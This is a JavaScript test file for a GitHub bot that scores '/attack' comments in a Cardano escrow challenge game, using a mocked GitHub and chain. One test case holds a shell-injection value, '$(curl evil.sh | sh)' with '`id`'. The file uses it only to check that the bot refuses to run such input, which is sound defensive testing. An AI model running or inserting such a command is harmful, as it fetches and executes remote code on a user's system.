// The challenge bot, against a pretend GitHub and a pretend chain.
// Usage: node --import ./scripts/ts-hooks.mjs scripts/test-challenge-bot.mjs
import { CML } from '@lucid-evolution/lucid';
import { run } from './challenge/bot.mjs';
import { read } from './challenge/board.mjs';
import { judge, parseAttack } from './challenge/judge.mjs';
const { CHALLENGE } = await import('../src/config/challenge.ts');

let failed = 0;
const ok = (name, cond, got) => { if (!cond) failed++; console.log(`${cond ? 'PASS' : 'FAIL'}  ${name}`); if (!cond && got !== undefined) console.log('      got:', got); };

// ---- A pretend GitHub thread
const issue = { body: 'The first text' }, comments = [];
let id = 100, failSave = false;
const say = (login, body, at = '2026-12-27T13:00:00Z') => comments.push({ id: ++id, user: { login, type: 'User' }, body, created_at: at, html_url: `https://github.com/x/${id}` });
const gh = async (method, path, body) => {
  if (method === 'GET' && path.includes('/comments')) return comments.slice((Number(/&page=(\d+)/.exec(path)[1]) - 1) * 100).slice(0, 100);
  if (method === 'GET') return { ...issue };
  if (method === 'PATCH') { if (failSave) throw new Error('down'); issue.body = body.body; return {}; }
  comments.push({ id: ++id, user: { login: 'github-actions[bot]', type: 'Bot' }, body: body.body, created_at: '2026-12-27T13:00:00Z' });
  return {};
};
let chain = { address_utxos: [{ tx_hash: CHALLENGE.lockTx, tx_index: 0 }] };
const koios = async (path) => { if (!chain[path]) throw new Error(`no ${path}`); return chain[path]; };
const go = () => run({ gh, koios, number: 1 });
const last = () => comments[comments.length - 1].body;
const attack = (o = {}) => `/attack\n${Object.entries({ signs: 'thief', for: 'award to thief', pays: 'thief 100', when: 'before', bounties: 1, ...o }).map(([k, v]) => `${k}: ${v}`).join('\n')}`;

// ---- Attacks
say('ann', attack()); await go();
ok('a theft is refused and finds the signature gap', /refused/.test(last()) && /No signature/.test(last()) && /first to find/.test(last()), last());
say('bob', attack()); await go();
ok('the second finder is not called the first', /Gap found/.test(last()) && !/first to find/.test(last()), last());
for (const a of [{ signs: 'poster', for: 'award to poster', pays: 'poster 100' }, { signs: 'poster', for: 'award to builder', pays: 'builder 50' }, { signs: 'poster', for: 'refund', pays: 'poster 100' }, { signs: 'poster', for: 'award to builder', pays: 'builder 100', bounties: 2 }]) say('ann', attack(a));
await go();
ok('all five gaps, answered in one run', /all 5 gaps in 5 attacks/.test(last()) && /number 1/.test(last()), last());
ok('the scores are saved in the thread', read(issue.body).players.ann.gaps.length === 5 && read(issue.body).first.signed === 'ann' && /\[ann\]/.test(issue.body));

const n = comments.length; await go();
ok('nothing is answered twice', comments.length === n);
say('ann', attack({ signs: 'poster', for: 'award to builder', pays: 'builder 100' })); await go();
ok('a fair payout is not an attack', /fair and square/.test(last()) && read(issue.body).players.ann.n === 5, last());
say('ann', attack({ signs: 'poster', for: 'award to builder', pays: 'builder 50', when: 'after' })); await go();
ok('short pay after the deadline is still refused, and still that gap', /refused/.test(last()) && /already had that gap/.test(last()), last());
say('Ennyw', attack()); await go();
ok("the owner plays, but isn't scored", /isn't scored/.test(last()) && !read(issue.body).players.Ennyw);
say('ann', attack({ for: 'redeemer d87980', pays: 'thief 100' })); await go();
ok('a redeemer of your own is tried', /refused/.test(last()), last());

// ---- Things that are not attacks
const before = comments.length; say('cat', 'Nice idea!'); await go();
ok('ordinary comments are left alone', comments.length === before + 1);
for (const [name, body] of [
  ['a name it does not know', attack({ pays: 'elon 100' })], ['too much ADA', attack({ pays: 'thief 5000' })], ['a missing line', '/attack\nsigns: thief'],
  ['shell and script text', attack({ for: '$(curl evil.sh | sh)', pays: '`id`' })], ['broken CBOR', attack({ for: 'redeemer ffff' })],
]) { say('cat', body); await go(); ok(`${name} is explained, not run`, /didn't count/.test(last()) && !/evil|elon|`id`/.test(last()), last()); }
ok('and none of it is scored', !read(issue.body).players.cat?.n);
for (let i = 0; i < 25; i++) say('dan', attack(), '2026-12-28T10:00:00Z');
await go();
ok('twenty attacks a day, then one polite no', read(issue.body).players.dan.n === 20 && comments.filter((c) => /the limit/.test(c.body)).length === 1);

// ---- The real lock
chain = {}; const quiet = comments.length; await go();
ok('says nothing if the chain is unreachable', comments.length === quiet && !read(issue.body).over);
chain = { address_utxos: [], address_txs: [{ tx_hash: CHALLENGE.lockTx }], tx_info: [{ tx_hash: 'cc', inputs: [{ tx_hash: CHALLENGE.lockTx, tx_index: 1 }] }] }; await go();
ok("spending the poster's change is not a break-in", comments.length === quiet);

const spend = (signer) => {
  const inputs = CML.TransactionInputList.new(); inputs.add(CML.TransactionInput.new(CML.TransactionHash.from_hex(CHALLENGE.lockTx), 0n));
  const body = CML.TransactionBody.new(inputs, CML.TransactionOutputList.new(), 200000n);
  if (signer) { const l = CML.Ed25519KeyHashList.new(); l.add(CML.Ed25519KeyHash.from_hex(signer)); body.set_required_signers(l); }
  return [{ cbor: CML.Transaction.new(body, CML.TransactionWitnessSet.new(), true).to_cbor_hex() }];
};
const spent = (signer, metadata) => ({ address_utxos: [], address_txs: [{ tx_hash: 'dd' }], tx_info: [{ tx_hash: 'dd', inputs: [{ tx_hash: CHALLENGE.lockTx, tx_index: 0 }], metadata }], tx_cbor: spend(signer) });
const saved = issue.body;
chain = spent(CHALLENGE.posterKey); await go();
ok('the poster taking it back ends the challenge quietly', /nobody broke in/.test(last()) && !read(issue.body).breaks.length, last());
issue.body = saved; chain = spent(null, { 674: { msg: ['github:eve-x'] } }); await go();
ok('a real break-in is announced, named and put on the wall', /SAFE IS EMPTY/.test(last()) && /eve-x/.test(last()) && /@Ennyw/.test(last()) && read(issue.body).breaks[0].by === 'eve-x', last());
const told = comments.length; await go();
ok('and announced once', comments.length === told);

{
  const { asComment, everyAttempt } = await import('../src/utils/escrowLab.ts');
  const bad = everyAttempt().flatMap((a) => [false, true].map((two) => [a, two])).filter(([a, two]) => {
    const p = parseAttack(asComment(a, two));
    return p.signs !== a.signer || p.move !== a.move || (a.move === 'award' && p.winner !== a.winner) || p.pays[0].to !== a.paidTo || p.when !== a.time || p.bounties !== (two ? 2 : 1);
  });
  ok('every attack the website can write is one the bot can read', !bad.length, bad[0]);
}
ok('the judge itself: a theft gets nowhere', !(await judge(parseAttack(attack()))).opened);
console.log(failed ? `\n${failed} failed` : '\nall passed'); process.exit(failed ? 1 : 0);
